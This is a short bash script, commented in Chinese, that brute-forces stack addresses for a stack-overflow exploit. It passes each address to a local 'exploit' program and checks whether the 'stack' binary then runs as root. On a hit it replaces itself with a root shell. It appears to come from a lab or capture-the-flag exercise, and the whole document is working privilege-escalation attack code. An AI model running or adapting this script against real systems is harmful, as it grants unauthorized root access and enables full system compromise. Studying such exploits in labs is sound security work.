#!/bin/bash
# 在当前 shell 环境里扫栈地址，命中后直接把当前进程换成 root shell
cd /tmp || exit 1
for lo in 0xfffff000 0xffffe000 0xffffd000 0xffffc000; do
    for i in $(seq 0 4 4092); do
        a=$(printf '0x%08x' $((lo + i)))
        ./exploit "$a" >/dev/null 2>&1
        out=$(echo id | ./stack 2>/dev/null)
        case "$out" in
            *euid=0*)
                echo "HIT $a  拿到 root shell"
                ./exploit "$a" >/dev/null 2>&1
                exec ./stack
                ;;
        esac
    done
done
echo "NO HIT"
